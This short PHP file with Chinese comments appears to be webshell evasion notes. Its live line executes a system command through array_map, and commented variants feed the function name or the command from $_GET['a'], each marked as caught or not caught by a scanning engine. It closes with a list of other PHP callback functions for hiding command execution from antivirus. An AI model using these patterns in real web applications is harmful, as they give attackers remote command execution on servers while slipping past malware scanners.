<?php
//1.0 Tips：使用回调函数可以发现查杀引擎对函数和函数的参数是否有对应的敏感性
array_map('system', array('whoami'));        //被查杀
//array_map($_GET['a'], array('whoami'));      //被查杀
//array_map('var_dump', array('whoami'));      //未被查杀
//array_map('system', array($_GET['a']));      //被查杀

//其他回调函数，感兴趣可以自行查找：
//array_filter() array_walk() array_map() array_reduce() array_walk_recursive()
//call_user_func_array() call_user_func() filter_var() filter_var_array()
//register_shutdown_function() register_tick_function() forward_static_call_array()
//uasort() uksort()

?>
